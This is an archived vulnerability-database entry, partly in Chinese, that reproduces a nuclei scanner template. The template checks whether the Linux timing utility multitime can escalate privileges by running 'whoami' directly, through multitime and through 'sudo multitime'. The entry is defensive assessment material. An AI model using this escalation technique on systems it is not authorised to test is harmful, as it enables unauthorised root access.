---
title: 'privesc-multitime: Multitime - Privilege Escalation'
cve: ''
severity: 高危
type: ''
vendor: ''
product: Multitime
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/code/privilege-escalation/linux/binary/privesc-multitime.yaml
biupoc_url: https://poc.biu.life/ti/lWQsW0HB7-K3-6bj-D6ucH3YTerVRbK9DmCai-8xFZp31daZT_ztHPsowgfuSzkJPsdx-lPgwYVyO9WRIOdUrozS5g
references:
- https://github.com/projectdiscovery/nuclei-templates/blob/main/code/privilege-escalation/linux/binary/privesc-multitime.yaml
- https://nuclei-templates.com/vulnerability/dast/
- https://gtfobins.org/#multitime
- https://github.com/ltratt/multitime
- https://mygit.osfipin.com/release/139076779
- https://www.piwheels.org/logs/0000/1146/3624.txt
---

# privesc-multitime: Multitime - Privilege Escalation

> 数据来源：[BiuPoC](https://poc.biu.life/ti/lWQsW0HB7-K3-6bj-D6ucH3YTerVRbK9DmCai-8xFZp31daZT_ztHPsowgfuSzkJPsdx-lPgwYVyO9WRIOdUrozS5g) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Multitime
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

multitime is a command-line utility that allows for the timing and execution of commands multiple times. It is often used for benchmarking and performance testing of commands and scripts, providing a convenient way to measure the execution time of a given task.

## PoC

```yaml
id: privesc-multitime

info:
  name: Multitime - Privilege Escalation
  author: daffainfo
  severity: high
  description: |
    multitime is a command-line utility that allows for the timing and execution of commands multiple times. It is often used for benchmarking and performance testing of commands and scripts, providing a convenient way to measure the execution time of a given task.
  reference:
    - https://gtfobins.github.io/gtfobins/multitime/
  metadata:
    verified: true
    max-request: 3
  tags: code,linux,multitime,privesc,local

self-contained: true
code:
  - engine:
      - sh
      - bash
    source: |
      whoami

  - engine:
      - sh
      - bash
    source: |
      multitime whoami

  - engine:
      - sh
      - bash
    source: |
      sudo multitime whoami

    matchers-condition: and
    matchers:
      - type: word
        part: code_1_response
        words:
          - "root"
        negative: true

      - type: dsl
        dsl:
          - 'contains(code_2_response, "root")'
          - 'contains(code_3_response, "root")'
        condition: or
# digest: 490a00463044022006faf6ef91e20f9656012ca0c37af7261e464ba1cf9074ecb06a882cd73f390502205c404e1c4547ec3f51e7e7fa31c6396d01f132354f675b11062e10de00ef67d5:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_privesc-multitime-multitime-privilege-escalation.yaml`](../../pocs/2025/2025_privesc-multitime-multitime-privilege-escalation.yaml)


## 参考链接

- https://github.com/projectdiscovery/nuclei-templates/blob/main/code/privilege-escalation/linux/binary/privesc-multitime.yaml
- https://nuclei-templates.com/vulnerability/dast/
- https://gtfobins.org/#multitime
- https://github.com/ltratt/multitime
- https://mygit.osfipin.com/release/139076779
- https://www.piwheels.org/logs/0000/1146/3624.txt
